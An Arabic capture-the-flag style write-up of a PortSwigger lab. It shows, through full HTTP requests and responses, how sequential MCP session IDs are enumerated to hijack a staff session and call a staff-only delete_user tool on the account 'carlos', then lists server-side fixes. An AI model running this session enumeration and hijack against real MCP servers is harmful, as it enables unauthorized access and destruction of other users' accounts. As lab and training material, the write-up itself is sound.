# [MCP session ID used for authentication](https://portswigger.net/web-security/mcp/lab-mcp-session-id-used-for-authentication)

## **`الهدف`**
استخدم سيرفر `MCP` لحذف حساب `Carlos`.
## **`خطوات الحل`**
سنقوم بتسجيل الدخول إلى حساب `wiener:peter` ونقوم بنسخ الـ `API Key`، ثم سنقوم بإرسال طلب تهيئة إلى `/mcp` مع وضع الـ `API Key` الخاص بـ `wiener` في ترويسة `Authorization: Bearer`
```http
POST /mcp HTTP/2
Host: 0a34009e04938086816f0c5e00360085.web-security-academy.net
Cookie: session=7x0caXs5fcb4H5gjBH1j9bGSpkWgRouy
Content-Type: application/json
Accept: application/json, text/event-stream
Authorization: Bearer 8CQ4WZKbvMgqhka3skklWi9neU8SxYmn
Content-Length: 157

{"jsonrpc":"2.0","id":1,"method":"initialize","params":{"protocolVersion":"2025-06-18","capabilities":{},"clientInfo":{"name":"repeater","version":"1.0"}}}

```

وسنجد أن الاستجابة تدل على النجاح بالإضافة لوجود ترويسة `Mcp-Session-Id`
```http
HTTP/2 200 OK
Content-Type: application/json; charset=utf-8
Mcp-Session-Id: 223848
X-Frame-Options: SAMEORIGIN
Content-Length: 164

{"jsonrpc":"2.0","id":1,"result":{"protocolVersion":"2025-06-18","capabilities":{"tools":{"listChanged":false}},"serverInfo":{"name":"shop-mcp","version":"1.0.0"}}}
```
وإذا جربنا إعادة إرسال الطلب مرات أخرى سنلاحظ أن قيمة ترويسة `Mcp-Session-Id` في الإستجابة تزداد بقيمة واحد في كل مرة

بعد ذلك سنقوم بتعديل الطلب لعرض الأدوات مع وضع ترويسة `Mcp-Session-Id: 223848` في الطلب وحذف ترويسة `Authorization: Bearer`
```http
POST /mcp HTTP/2
Host: 0a34009e04938086816f0c5e00360085.web-security-academy.net
Cookie: session=7x0caXs5fcb4H5gjBH1j9bGSpkWgRouy
Content-Type: application/json
Accept: application/json, text/event-stream
Mcp-Session-Id: 223841
Content-Length: 46

{"jsonrpc":"2.0","id":2,"method":"tools/list"}
```

وعن طريق فحص الاستجابة
```http
HTTP/2 200 OK
Content-Type: application/json; charset=utf-8
X-Frame-Options: SAMEORIGIN
Content-Length: 868

{"jsonrpc":"2.0","id":2,"result":{"tools":[{"name":"list_products","title":"List products","description":"Lists the products currently for sale. Optionally filter by category, for example \"Gifts\".","inputSchema":{"type":"object","properties":{"category":{"type":"string","description":"Only return products in this category"}},"required":[],"additionalProperties":false}},{"name":"get_product","title":"Get product","description":"Gets the details of a single product by its ID.","inputSchema":{"type":"object","properties":{"productId":{"type":"string","description":"The product ID"}},"required":["productId"],"additionalProperties":false}},{"name":"get_account_details","title":"Get account details","description":"Gets the username and email address of your account.","inputSchema":{"type":"object","properties":{},"required":[],"additionalProperties":false}}]}}
```

لن نجد هناك أداة تقوم بحذف الحسابات، ولذلك سنظل نكرر إرسال الطلب مع تقليل  قيمة ترويسة `Mcp-Session-Id` ونقوم بفحص الإستجابة في كل مرة بحثًا عن أداة لحذف المستخدم وبعد عدة محاولات سنجدها وبالنسبة لي فقد وجدتها في الترويسة بقيمة `223841` 
```http
POST /mcp HTTP/2
Host: 0a34009e04938086816f0c5e00360085.web-security-academy.net
Cookie: session=7x0caXs5fcb4H5gjBH1j9bGSpkWgRouy
Content-Type: application/json
Accept: application/json, text/event-stream
Mcp-Session-Id: 223841
Content-Length: 46

{"jsonrpc":"2.0","id":2,"method":"tools/list"}
```

والاستجابة ستكون كالتالي:
```http
HTTP/2 200 OK
Content-Type: application/json; charset=utf-8
X-Frame-Options: SAMEORIGIN
Content-Length: 1340

{"jsonrpc":"2.0","id":2,"result":{"tools":[{"name":"list_products","title":"List products","description":"Lists the products currently for sale. Optionally filter by category, for example \"Gifts\".","inputSchema":{"type":"object","properties":{"category":{"type":"string","description":"Only return products in this category"}},"required":[],"additionalProperties":false}},{"name":"get_product","title":"Get product","description":"Gets the details of a single product by its ID.","inputSchema":{"type":"object","properties":{"productId":{"type":"string","description":"The product ID"}},"required":["productId"],"additionalProperties":false}},{"name":"get_account_details","title":"Get account details","description":"Gets the username and email address of your account.","inputSchema":{"type":"object","properties":{},"required":[],"additionalProperties":false}},{"name":"list_users","title":"List users","description":"Staff only. Lists every customer account.","inputSchema":{"type":"object","properties":{},"required":[],"additionalProperties":false}},{"name":"delete_user","title":"Delete user","description":"Staff only. Permanently deletes a customer account.","inputSchema":{"type":"object","properties":{"username":{"type":"string","description":"The account to delete"}},"required":["username"],"additionalProperties":false}}]}}
```

ولذلك سنقوم بإستخدام أداة الحذف لحذف `Carlos` مع مراعاة وضع قيمة ترويسة `Mcp-Session-Id` التي أظهرت لنا أداة الحذف في الخطوة السابقة ليكون لنا صلاحية استخدامها
```http
POST /mcp HTTP/2
Host: 0a34009e04938086816f0c5e00360085.web-security-academy.net
Cookie: session=7x0caXs5fcb4H5gjBH1j9bGSpkWgRouy
Content-Type: application/json
Accept: application/json, text/event-stream
Mcp-Session-Id: 223841
Content-Length: 167

{
  "jsonrpc": "2.0",
  "id": 6,
  "method": "tools/call",
  "params": {
    "name": "delete_user",
    "arguments": {
      "username": "carlos"
    }
  }
}
```

وسنجد أن الاستجابة تدل على النجاح لننتهي من حل اللاب.
```http
HTTP/2 200 OK
Content-Type: application/json; charset=utf-8
X-Frame-Options: SAMEORIGIN
Content-Length: 103

{"jsonrpc":"2.0","id":6,"result":{"content":[{"type":"text","text":"Deleted carlos"}],"isError":false}}
```
## **`ترقيع الثغرة`**
يجب ألا يعتمد سيرفر `MCP` نهائياً على ترويسة `Mcp-Session-Id` كآلية للمصادقة `Authentication`، بل يجب فرض التحقق من هوية المستخدم وصلاحياته بشكل مستقل في كل طلب يُرسل إلى نقطة النهاية `/mcp` عبر ترويسة `Authorization: Bearer` (مثل `API Key` أو رمز `OAuth` صالح) وفقاً لمواصفات بروتوكول `MCP`، بحيث يقتصر دور `Mcp-Session-Id` فقط على تتبع حالة الجلسة `Session State Correlation` وليس إثبات الهوية.

ولضمان عدم إساءة استخدام معرفات الجلسة بين المستخدمين المصادق عليهم، فيجب ربط كل `Mcp-Session-Id` بهوية المستخدم المصادق عليه `Session Binding` على مستوى السيرفر `Server-Side` وقت إنشاء الجلسة في طلب `initialize`، والتحقق في كل طلب لاحق مثل `tools/list` و `tools/call` من أن `Mcp-Session-Id` المرسل يعود فعلياً لنفس صاحب الرمز المرسل في ترويسة `Authorization`، مع رفض الطلب فوراً بحالة `401 Unauthorized` أو `403 Forbidden` في حال عدم التطابق أو غياب ترويسة المصادقة.

ويجب توليد قيم `Mcp-Session-Id` باستخدام مولد أرقام عشوائية آمن تشفيرياً `CSPRNG` وبإنتروبيا عالية (مثل `UUID v4` أو قيمة عشوائية لا تقل عن `128` بت) بدلًا من الأرقام المتسلسلة القابلة للتخمين مثل `223848`، وذلك لمنع المهاجم من التنبؤ بمعرفات جلسات المستخدمين الآخرين أو تعدادها `Session Enumeration`.

ويجب تطبيق سياسة صارمة لإدارة دورة حياة الجلسة `Session Lifecycle Management` تتضمن تحديد مدة صلاحية قصيرة للجلسة `Session Timeout` وإبطال `Mcp-Session-Id` فوراً عند انتهاء الاتصال أو تسجيل الخروج أو إلغاء الـ `API Key`، وذلك لتقليل النافذة الزمنية المتاحة لاستغلال أي معرف جلسة في حال تسربه.

ويجب تفعيل حدود معدل الطلبات `Rate Limiting` والتسجيل والمراقبة الأمنية `Security Logging & Monitoring` على نقطة النهاية `/mcp` لاكتشاف وحظر محاولات التخمين المتكرر لقيم `Mcp-Session-Id` أو إرسال طلبات تحتوي على معرفات جلسات غير صالحة أو تابعة لمستخدمين آخرين، مع إرجاع رسائل خطأ عامة وموحدة لا تكشف ما إذا كان معرف الجلسة موجودًا بالفعل أم لا.
